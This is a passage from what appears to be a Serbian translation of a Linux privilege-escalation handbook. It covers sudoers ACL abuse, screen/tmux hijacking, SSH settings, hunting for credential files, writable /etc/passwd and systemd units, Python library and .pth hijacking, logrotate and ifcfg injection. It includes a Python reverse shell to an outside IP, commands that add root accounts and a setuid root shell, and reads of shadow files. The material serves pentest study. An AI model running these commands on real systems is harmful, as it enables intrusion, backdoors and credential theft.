Ако видите нешто попут `user:alice:rw-`, корисник може да дода sudo правило упркос рестриктивним битовима режима:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Ово је ACL пут за постојаност/повишење привилегија са великим утицајем, јер га је лако превидети приликом прегледа који се ослања само на `ls -l`.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Отворене љуске

Приступ GNU Screen сесији другог корисника зависи од **конфигурације и ACL-а покренуте сесије**, а не само од њене верзије. [Документација GNU Screen-а](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) наводи да програм мора бити изграђен са подршком за више корисника; `multiuser on` и дозвола `acladd` или одговарајућа дозвола `aclchg` омогућавају другом кориснику да се прикључи. [Приручник такође захтева setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) за проналажење сесије другог корисника. Само видљива сокет-датотека у власништву корисника root или бинарна датотека `screen` са SUID битом не доказују да је могуће прикључити се на љуску са root привилегијама. Пре него што то сматрате начином за ескалацију привилегија, потврдите да је активна сесија вишекорисничка, да тренутни корисник има ефективну дозволу за унос команди и њихово извршавање и да се љуска у тој сесији покреће као привилеговани власник.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>отимање сесија screen-а

**Прикажи screen сесије**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![Отимање screen сесија — локације сокета (неки системи једну приказују као симболичку везу ка другој): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**Прикачи се на сесију**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>отимање tmux сесија

Ово је био проблем са **старијим верзијама tmux-а**. Нисам успео да отмем tmux сесију (v2.1) коју је покренуо root, као непривилеговани корисник.

**Прикажи tmux сесије**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Локације сокета (неки системи једну приказују као симболичку везу ка другој) — отимање tmux сесија: tmux -S /tmp/dev sess ls Приказ помоћу тог сокета; можете покренути tmux сесију на том сокету...](<../../images/image (837).png>)

**Прикачи се на сесију**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Погледајте **HTB машину Valentine** као пример.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Предвидљив PRNG у Debian OpenSSL-у — CVE-2008-0166

Кључеви генерисани помоћу погођених Debian или изведених OpenSSL верзија током историјског периода рањивости можда имају предвидљиву случајност; тренутна дистрибуција на хосту или закрпљена верзија OpenSSL-а не утврђују како је генерисан старији кључ. Проверите **конкретан кључ** у односу на одговарајућу историјску црну листу и његово порекло. У [Debian-овом приручнику `ssh-vulnkey`](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) описана је провера јавних кључева и датотеке `authorized_keys`, а у [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) забележена је исправка за OpenSSL. Ставка у датотеци `authorized_keys` привилегованог налога указује на могућност ескалације само ако је одговарајући приватни кључ могуће повратити и ако важећа SSH политика и даље прихвата тај кључ за тај налог; слаб **кључ хоста** сам по себи није акредитив за пријаву. Замените компромитоване кључеве и уклоните стара овлашћења за њих.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>Занимљиве вредности SSH конфигурације

- **PasswordAuthentication:** Одређује да ли је дозвољена аутентификација лозинком. Подразумевана вредност у изворном OpenSSH-у је `yes`; конфигурација дистрибуције може је заменити.
- **PubkeyAuthentication:** Одређује да ли је дозвољена аутентификација јавним кључем. Подразумевана вредност је `yes`.
- **PermitEmptyPasswords**: Када је дозвољена аутентификација лозинком, одређује да ли сервер дозвољава пријаву налозима са празним низом лозинке. Подразумевана вредност је `no`.

### <span class="translation-source-anchor" id="login-control-files"></span>Датотеке за контролу пријављивања

Ове датотеке утичу на то ко може да се пријави и на који начин:

- **`/etc/nologin`**: ако постоји, блокира пријављивање корисника који нису root и приказује њену поруку.
- **`/etc/securetty`**: ograničava gde root može da se prijavi (dozvoljene TTY sesije).
- **`/etc/motd`**: poruka nakon prijave (može da otkrije detalje o okruženju ili održavanju).

### PermitRootLogin

Određuje da li root može da se prijavi pomoću ssh-a. Podrazumevana vrednost u upstream verziji OpenSSH-a je `prohibit-password`; konfiguracija distribucije može da je nadjača. Moguće vrednosti:

- `yes`: root može da se prijavi pomoću lozinke i privatnog ključa
- `without-password` ili `prohibit-password`: root može da se prijavi samo pomoću privatnog ključa
- `forced-commands-only`: root može da se prijavi samo pomoću privatnog ključa i ako su navedene opcije komandi
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Pouzdani izdavaoci SSH korisničkih sertifikata

`TrustedUserCAKeys` navodi javne ključeve za koje sshd veruje da potpisuju sertifikate **korisnika** . Ako je odgovarajući privatni CA ključ čitljiv korisniku sa nižim privilegijama, proverite ko može da pribavi sertifikat i kao koje naloge bi mogao da se autentifikuje. `AuthorizedPrincipalsFile` ili `AuthorizedPrincipalsCommand` mogu da ograniče prihvaćena imena; ako nijedno nije konfigurisano, sertifikat mora da sadrži ime ciljnog naloga. `PermitRootLogin prohibit-password` blokira autentifikaciju root-a lozinkom, ali i dalje može da dozvoli autentifikaciju sertifikatom. Sama izložena putanja do ključa ne dokazuje da je pristup moguć: proverite par javnog i privatnog ključa, efektivna pravila `Match`, pravila naloga, lozinku za ključ, opoziv i prihvaćene algoritme potpisa. Ne uključujte bajtove privatnog ključa u izlaz enumeracije. Pogledajte [priručnik za konfiguraciju OpenSSH servera](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

Privatni CA ključ može biti upotrebljiv i **ako nije čitljiv** trenutnom korisniku, ukoliko pravilo delegiranja privilegija dozvoljava tom korisniku da pod identitetom vlasnika ključa pozove neograničeni [potpisivač sertifikata kao što je `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s). Uporedite tačnu dozvoljenu komandu i argumente sa pristupom naloga potpisivača ključu, javnim CA-om kojem veruje efektivna konfiguracija sshd-a, principalom prihvaćenim za ciljni nalog, važenjem sertifikata i pravilima prijavljivanja za taj nalog. Delegirana komanda za potpisivanje ili sama pouzdana CA datoteka ne dokazuju pristup drugom nalogu; nemojte potpisivati probni sertifikat tokom pasivne enumeracije.

Za zasebnu putanju poverenja ka CA-u po nalogu pogledajte [zabunu oko separatora principala SSH sertifikata](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### AuthorizedKeysFile

Određuje datoteke koje sadrže javne ključeve koji mogu da se koriste za autentifikaciju korisnika. Može da sadrži tokene kao što je `%h`, koji će biti zamenjeni kućnim direktorijumom. **Možete da navedete apsolutne putanje** (koje počinju sa `/`) ili **relativne putanje od korisnikovog kućnog direktorijuma**. Na primer:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Ta konfiguracija znači da će ssh, ako pokušate da se prijavite pomoću **privatnog** ključa korisnika „**testusername**“, uporediti javni ključ vašeg ključa sa onima koji se nalaze u `/home/testusername/.ssh/authorized_keys` i `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

Prosleđivanje SSH agenta omogućava vam da **koristite lokalne SSH ključeve umesto da ostavljate ključeve** (bez lozinki!) na serveru. Tako ćete moći da **pređete** preko ssh-a **na jedan host** , a zatim odatle da **pređete na drugi** host **pomoću** **ključa** koji se nalazi na vašem **početnom hostu**.

Ovu opciju treba da podesite u `$HOME/.ssh.config` ovako:

```
Host example.com
  ForwardAgent yes
```

Imajte na umu da će, ako je `Host` podešen na `*` svaki put kada korisnik pređe na drugu mašinu, taj host moći da pristupi ključevima (što predstavlja bezbednosni problem).

Datoteka `/etc/ssh_config` može da **nadjača** ove **opcije** i da dozvoli ili zabrani ovu konfiguraciju.\
Datoteka `/etc/sshd_config` može da **dozvoli** ili **zabrani** prosleđivanje ssh-agent-a pomoću ključne reči `AllowAgentForwarding` (podrazumevano je dozvoljeno).

Ako primetite da je prosleđivanje agenta podešeno u nekom okruženju, pročitajte sledeću stranicu jer **možda možete da ga zloupotrebite za eskalaciju privilegija**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>Zanimljive datoteke

### <span class="translation-source-anchor" id="profiles-files"></span>Datoteke profila

Datoteka `/etc/profile` i datoteke u direktorijumu `/etc/profile.d/` predstavljaju **skripte koje se izvršavaju kada korisnik pokrene novu ljusku**. Zato, ako možete da **pišete u neku od njih ili da je izmenite, možete da eskalirate privilegije**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Ako pronađete neku neobičnu skriptu profila, trebalo bi da proverite da li sadrži **osetljive podatke**.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Datoteke passwd/shadow

U zavisnosti od operativnog sistema, datoteke `/etc/passwd` i `/etc/shadow` mogu imati drugačije nazive ili mogu postojati njihove rezervne kopije. Zato se preporučuje da **pronađete sve** i **proverite da li možete da ih čitate** kako biste utvrdili **da li se u njima nalaze heševi** :

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

Ponekad se u datoteci `/etc/passwd` (ili ekvivalentnoj) mogu pronaći **heševi lozinki** .

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>Datoteka /etc/passwd sa dozvolom upisa

Najpre generišite lozinku pomoću jedne od sledećih komandi.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Zatim dodajte korisnika `hacker` i postavite generisanu lozinku.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Npr.: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Sada možete da koristite komandu `su` sa `hacker:hacker`

Umesto toga, možete da upotrebite sledeće redove da biste dodali probnog korisnika bez lozinke.\
UPOZORENJE: time možete da narušite postojeću bezbednost mašine.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

NAPOMENA: Na BSD platformama, `/etc/passwd` se nalazi u datotekama `/etc/pwd.db` i `/etc/master.passwd`, a `/etc/shadow` je preimenovana u `/etc/spwd.db`.

Trebalo bi da proverite da li možete da **pišete u neke osetljive datoteke**. Na primer, možete li da pišete u neku **datoteku konfiguracije usluge**?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Na primer, ako mašina pokreće server **tomcat** i možete da **izmenite Tomcat-ovu konfiguracionu datoteku usluge u direktorijumu /etc/systemd/,** možete da izmenite redove:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Vaša zadnja vrata biće izvršena sledeći put kada se tomcat pokrene.

### <span class="translation-source-anchor" id="check-folders"></span>Proverite direktorijume

Sledeći direktorijumi mogu da sadrže rezervne kopije ili zanimljive podatke: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (Verovatno nećete moći da pročitate poslednji, ali pokušajte)

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>Neobične lokacije/datoteke u vašem vlasništvu

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>Izmenjene datoteke u poslednjih min minuta

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>SQLite datoteke baze podataka

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

Kod čitljivih baza podataka aplikacije, pregledajte nazive tabela i kolona u potrazi za korisničkim imenima i heševima lozinki. Pronalaženje heša, vraćanje njegove lozinke i dokazivanje da se ona ponovo koristi za lokalni nalog odvojeni su koraci; generički heksadecimalni niz od 32 znaka nije dovoljan da bi se zaključilo da je reč o MD5 hešu ili da postoji pristup nalogu.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml datoteke

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

Ako čitljiva istorija komandne ljuske sadrži komandu `sudo` iza koje sledi kratak red nalik lozinki, ručno pregledajte okolne redove. Lozinka uneta u uobičajeni upit `sudo` komande ne čuva se u istoriji komandne ljuske; naredni red može biti slučajno unet u komandnu ljusku, ali nije dokaz da je reč o važećoj lozinci. Oznaka `.sudo_as_admin_successful` beleži prethodnu upotrebu, a ne trenutno ovlašćenje.

### <span class="translation-source-anchor" id="hidden-files"></span>Skrivene datoteke

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Skripte/binarne datoteke u PATH-u**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Veb datoteke**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Rezervne kopije**

Pregledajte čitljive datoteke u direktorijumima rezervnih kopija, kao i datoteke čiji **nazivi** sadrže `backup`: arhiva nejasnog naziva ili sa nastavkom koji ukazuje na šifrovanje i dalje može otkriti stare podatke aplikacije. Šifrovana arhiva je samo potencijalno izložena datoteka. Oporavak lozinke, pregled njenog sadržaja, pronalaženje heša aplikacije i provera da li se ta lozinka koristi i za Unix nalog odvojeni su koraci koje treba proveriti; heš u arhivi ne dokazuje mogućnost lokalnog prijavljivanja.

Čitljive rezervne kopije virtuelnih mašina zaslužuju isti pregled. VirtualBox konfiguracija `.vbox` može da otkrije povezane `.vdi` slike i sadrži metapodatke o šifrovanom ključu diska; [VirtualBox dokumentuje da se šifrovani ključ podataka čuva u konfiguraciji virtuelne mašine](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). Konfiguracija i slika diska moraju biti dostupne da bi bio moguć pregled diska van mreže. Sveska za gostujući sistem može imati sopstveni [LUKS sloj šifrovanja](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc), za koji je potreban poseban ključ. Čak i nakon ovlašćenog dešifrovanja, stare skripte ili konfiguracija mogu sadržati lozinku; pre nego što ovo nazovete lokalnom eskalacijom privilegija, utvrdite da li je akreditiv i dalje važeći za nalog na hostu i da li njegova efektivna `sudo` politika dozvoljava izvršavanje privilegovane komande. Popišite putanje i dozvole bez kopiranja, dešifrovanja ili montiranja slika tokom pasivnog pretraživanja.

Pri pregledanju čitljive arhive, najpre izlistajte nazive datoteka u njoj, pre nego što bilo šta raspakujete: moguće je da sadrži skrivene datoteke za autentifikaciju, materijal sa kodovima za oporavak ili SSH ključeve, čak i ako su aktivne kopije zaštićene. Nazivi datoteka samo ukazuju na trag; zasebno proverite materijal i da li se nalog koristi i na drugim mestima.

Dajte prednost **čitljivim arhivama u vlasništvu drugog korisnika** u direktorijumima rezervnih kopija, posebno arhivama čiji je vlasnik root i onima kojima se može pristupiti članstvom u grupi. Stara arhiva može sadržati konfiguraciju ili tajnu za autentifikaciju, čak i kada je aktivna kopija zaštićena. Kod lokalnog korisničkog interfejsa za rezervne kopije, kao što je [Backrest](https://garethgeorge.github.io/backrest/), proverite efektivni nalog servisa i da li korisnik sa nižim privilegijama može da čita njegovu konfiguraciju ili da se autentifikuje u interfejsu. Njegove [kuke](https://garethgeorge.github.io/backrest/docs/hooks) i [interfejs za restic komande](https://github.com/garethgeorge/backrest/blob/main/proto/v1/service.proto) mogu da rade sa dozvolama demona za pristup datotekama i izvršavanje komandi; sam slušalac na povratnoj petlji ne određuje uticaj. `passwordBcrypt` у Backrest-у је bcrypt хеш кодиран у base64 формату у његовом [коду за аутентификацију](https://github.com/garethgeorge/backrest/blob/main/internal/auth/auth.go), а не лозинка у отвореном тексту. Пре него што изложену архиву или кориснички интерфејс сматрате границом привилегија, потврдите идентитет сервиса, важеће акредитиве и приступ релевантном плану или репозиторијуму.

```bash
find /var /etc /bin /sbin /home /usr/local/bin /usr/local/sbin /usr/bin /usr/games /usr/sbin /root /tmp -type f \( -name "*backup*" -o -name "*\.bak" -o -name "*\.bck" -o -name "*\.bk" \) 2>/dev/null
```

### <span class="translation-source-anchor" id="known-files-containing-passwords"></span>Познате датотеке које садрже лозинке

Прочитајте код алатке [**linPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS); она претражује **неколико могућих датотека које могу да садрже лозинке**.\
**Још једна занимљива алатка** коју можете користити за то је [**LaZagne**](https://github.com/AlessandroZ/LaZagne), апликација отвореног кода која служи за преузимање великог броја лозинки сачуваних на локалном рачунару са системом Windows, Linux или Mac.

Ако је датотека `/etc/guacamole/guacamole.properties` читљива, прегледајте њена подешавања везе са базом података `mysql-*`, `postgresql-*` или `sqlserver-*`. Ако је налог овлашћен да чита Guacamole JDBC табеле, `guacamole_connection_parameter` може да садржи сачуване вредности за SSH: `username`, `password`, `private-key` или `passphrase`. Почните од ID-јева веза и назива параметара, па прегледајте само релевантне редове; сачувана вредност може бити динамички токен или упућивање на трезор, а не тајна која се може поново користити. Погледајте [Guacamole JDBC шему](https://guacamole.apache.org/doc/gug/jdbc-auth-schema.html) и [SSH параметре везе](https://guacamole.apache.org/doc/gug/configuring-guacamole.html).

[Управљач лозинкама pswm](https://github.com/Julynx/pswm#usage) подразумевано чува шифровани трезор на путањи `~/.local/share/pswm/pswm`. Ако је видљив трезор другог корисника, проверите власништво над њим и да ли ваш налог заиста може да га чита. Сама путања до трезора не открива акредитиве; опоравак главне лозинке, проналажење лозинке налога која се може поново користити и потврда привилегија тог налога засебни су кораци.

[Подразумевана база података алатке Passpie](https://passpie.readthedocs.io/en/latest/faq.html#what-is-a-passpie-database) је `~/.passpie/`, са привеском кључева `.keys` и шифрованим датотекама акредитива `.pass` у директоријумима група. Видљиви директоријум базе података само је назнака путање: потврдите приступ кључу и релевантном шифрованом уносу, проверите да ли је потребна главна лозинка и да ли опорављени акредитив припада налогу са већим привилегијама. Passpie подржава и [прилагођене путање до базе података](https://passpie.readthedocs.io/en/latest/getting_started.html#multiple-databases), тако да подразумевана путања не обухвата све могућности. Аутоматизовано пописивање треба да приказује метаподатке, без извоза акредитива или исписивања материјала кључа.

### <span class="translation-source-anchor" id="logs"></span>Evidencija

Ако можете да читате дневнике, можда ћете у њима пронаћи **занимљиве/поверљиве информације**. Што је дневник чуднији, то ће вероватно бити занимљивији.\
Такође, неки „**лоше**“ конфигурисани (са уметнутим бацкдором?) **дневници ревизије** могу да омогуће **бележење лозинки** у дневнике ревизије, као што је објашњено у овом посту: [https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/](https://www.redsiege.com/blog/2019/05/logging-passwords-on-linux/).<sup>[[36]](#references)</sup>

```bash
aureport --tty | grep -E "su |sudo " | sed -E "s,su|sudo,${C}[1;31m&${C}[0m,g"
grep -RE 'comm="su"|comm="sudo"' /var/log* 2>/dev/null
```

За **читање дневника, група** [**adm**](../../user-information/interesting-groups-linux-pe/index.html#adm-group) биће веома корисна.

### <span class="translation-source-anchor" id="shell-files"></span>Датотеке шкољке

```bash
~/.bash_profile # if it exists, read it once when you log in to the shell
~/.bash_login # if it exists, read it once if .bash_profile doesn't exist
~/.profile # if it exists, read once if the two above don't exist
/etc/profile # only read if none of the above exists
~/.bashrc # if it exists, read it every time you start a new shell
~/.bash_logout # if it exists, read when the login shell exits
~/.zlogin #zsh shell
~/.zshrc #zsh shell
```

### <span class="translation-source-anchor" id="generic-creds-searchregex"></span>Претрага генеричких акредитива/регуларних израза

Такође би требало да потражите датотеке које садрже реч „**password**“ у **називу** или у **садржају**, као и да проверите IP адресе и адресе е-поште у дневницима, или обрасце хешева помоћу регуларних израза.\
Neću ovde navoditi kako se sve ovo radi, ali ako vas zanima, možete da proverite poslednje provere koje obavlja [**linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/blob/master/linPEAS/linpeas.sh).

## <span class="translation-source-anchor" id="writable-files"></span>Datoteke u koje može da se upisuje

### <span class="translation-source-anchor" id="python-library-hijacking"></span>Otmica Python biblioteke

Ako znate **gde** će se izvršavati Python skripta i **možete da upisujete u** taj direktorijum ili možete da **menjate Python biblioteke**, možete da izmenite biblioteku operativnog sistema i ubacite zadnja vrata u nju (ako možete da upisujete u direktorijum u kojem će se izvršavati Python skripta, kopirajte i nalepite biblioteku os.py).

Da biste **ubacili zadnja vrata u biblioteku** , samo dodajte sledeći red na kraj biblioteke os.py (promenite IP i PORT):

```python
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.10.14.14",5678));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);
```

#### <span class="translation-source-anchor" id="writable-pth-processed-by-siteaddsitedir"></span>Datoteka `.pth` u koju može da se upisuje, a koju obrađuje `site.addsitedir()`

Nemojte smatrati da je `site.addsitedir(DIR)` isto što i `sys.path.append(DIR)`. Ona takođe obrađuje svaku datoteku `*.pth` u direktorijumu `DIR`. Red koji počinje sa `import`, iza kojeg sledi razmak ili tabulator, izvršava se kao Python kôd. Redovi sa putanjama se, umesto toga, razrešavaju u odnosu na direktorijum site i dodaju se samo ako postoje.<sup>[[38]](#references)</sup>

Ovo dovodi do eskalacije privilegija kada program sa privilegijama, koji sme da se pokreće pomoću sudo-a ili na drugi način, pozove `site.addsitedir()` nad direktorijumom u koji trenutni korisnik ili neka od njegovih grupa mogu da upisuju. Kôd iz datoteke `.pth` izvršava se dok privilegovani program podešava svoju putanju za uvoz, pre nego što se pokrene njegova uobičajena radnja.<sup>[[38]](#references)[[39]](#references)</sup>

```bash
# Find explicit consumers and inspect every selected directory's ownership
grep -R "site\.addsitedir" /opt /usr/local 2>/dev/null
namei -l /opt/app/plugins/dev
find /opt/app/plugins/dev -maxdepth 1 -type f -name '*.pth' -ls

# Verify execution through a one-line path configuration file
printf '%s\n' "import os; os.system('id')" > /opt/app/plugins/dev/probe.pth
sudo /usr/bin/python3 /opt/app/controller.py status
```

Izvršni sadržaj datoteke `.pth` mora da stane u jedan red, ali tačka-zarez omogućava navođenje više naredbi. Na primer, putanja izvršavanja sa privilegijama root može da napravi kopiju Bash-a sa setuid bitom; pokrenite Bash sa opcijom `-p` kako bi zadržao svoj efektivni ID.<sup>[[39]](#references)</sup>

```bash
printf '%s\n' "import os; os.system('cp /bin/bash /tmp/rootshell; chmod 4755 /tmp/rootshell')" \
  > /opt/app/plugins/dev/pwn.pth
sudo /usr/bin/python3 /opt/app/controller.py status
/tmp/rootshell -p
```

Opcija `-S` samo onemogućava automatsku Python inicijalizaciju modula `site`. Ona ne štiti program koji izričito uveze `site` i pozove `site.addsitedir()`. Uklonite direktorijume u koje napadač može da upisuje iz privilegovanih putanja za uvoz i zahtevajte da direktorijum i njegove datoteke `.pth` budu u vlasništvu privilegovanog administratora i da samo on može da upisuje u njih.<sup>[[38]](#references)[[39]](#references)</sup>

### <span class="translation-source-anchor" id="logrotate-exploitation"></span>Eksploatacija logrotate-a

Privilegovani zadatak `logrotate` može da omogući upisivanje datoteke između korisnika kada zaista rotira dnevnik u direktorijumu koji korisnik sa nižim privilegijama može da zameni ili preusmeri tokom rotacije. Sama činjenica da može da se upisuje u dnevnik samo je nagoveštaj. Potvrdite tačno aktivno pravilo i njegove direktive `create`, `olddir` i `su`; efektivni identitet planera zadataka; prava upisivanja i pretraživanja nad nadređenim direktorijumom dnevnika; kao i to da li instalirana verzija i pravila dozvoljavaju promenu odredišta. Da bi upisivanje u datoteku za pokretanje dovelo do izvršavanja naredbi, kasnije pokrenuta privilegovana ljuska mora i da učita nastalu datoteku. Pregledajte raspored, pravilo, verziju/paket i metapodatke putanje, bez pokretanja rotacije ili pokušaja da izazovete trku.

> [!TIP]
> Nemojte smatrati da je `3.18.0`, niti bilo koji niz verzije, sam po sebi granica za procenu mogućnosti eksploatacije. [Dnevnik izmena izvornog projekta](https://github.com/logrotate/logrotate/blob/main/ChangeLog.md) beleži ojačavanje zaštite direktorijuma i simboličkih veza u više izdanja, a distribucije mogu da prenesu ispravke u starije verzije. [Priručnik izvornog projekta](https://github.com/logrotate/logrotate/blob/main/logrotate.8.in) preporučuje direktivu `su` kada root rotira dnevnike u direktorijumima kojima upravljaju korisnici bez privilegija; proverite efektivno pravilo i stvarno ponašanje.

Detaljnije informacije o ranjivosti možete pronaći na ovoj stranici: [https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition](https://tech.feedyourhead.at/content/details-of-a-logrotate-race-condition).<sup>[[37]](#references)</sup>

Ovu ranjivost možete da iskoristite pomoću alata [**logrotten**](https://github.com/whotwagner/logrotten).

Ова рањивост је веома слична рањивости [**CVE-2016-1247**](https://www.cvedetails.com/cve/CVE-2016-1247/) **(nginx евиденције),** па кад год откријете да можете да мењате евиденције, проверите ко управља њима и да ли можете да повећате привилегије тако што ћете заменити евиденције симболичким везама.

### <span class="translation-source-anchor" id="etcsysconfignetwork-scripts-centosredhat"></span>/etc/sysconfig/network-scripts/ (CentOS/Red Hat)

**Референца рањивости:** [**https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure\&qid=e026a0c5f83df4fd532442e1324ffa4f**](https://vulmon.com/exploitdetails?qidtp=maillist_fulldisclosure&qid=e026a0c5f83df4fd532442e1324ffa4f).<sup>[[20]](#references)</sup>

Датотека `ifcfg-*` представља траг који треба проверити када корисник са нижим привилегијама може да је направи или измени **и** када ће привилегована путања за активирање мреже прочитати баш ту датотеку. Проверите стварне дозволе за датотеку и директоријум, изабрани мрежни интерфејс, инсталирану имплементацију `ifup`/`ifdown` и ко је покреће. Само то што је датотека уписива не покреће извршавање. [Водич компаније Red Hat за умрежавање у RHEL-у 7](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/7/html/networking_guide/sec-using_networkmanager_with_sysconfig_files) прави разлику између застарелих мрежних скрипти и NetworkManager-а: овај други сам по себи не покреће прве. [Документација за RHEL 8](https://docs.redhat.com/en/documentation/red_hat_enterprise_linux/8/html/configuring_and_managing_networking/assembly_legacy-network-scripts-support-in-rhel_configuring-and-managing-networking) наводи да његове подразумеване команде `ifup`/`ifdown` користе NetworkManager, док опциони застарели пакет обезбеђује скрипте љуске.

На систему који заиста користи привилеговане застареле скрипте, додела у датотеци `ifcfg-*` без наводника, која се учитава у љуску, као што је `NAME=`, може да пређе границу извршавања кода. Проверите тачан парсер, вредност и путању активације; немојте закључивати да се садржај тумачи као команда љуске само на основу имена датотеке или присуства NetworkManager-а. Омотач команде дозвољен преко sudo-а који уписује улаз корисника у датотеку `ifcfg-*`, а затим позива застарели `ifup`, представља засебан пут до ове границе чак и када корисник не може директно да уређује датотеку.

На пример: _/etc/sysconfig/network-scripts/ifcfg-1337_

```bash
NAME=Network /bin/id
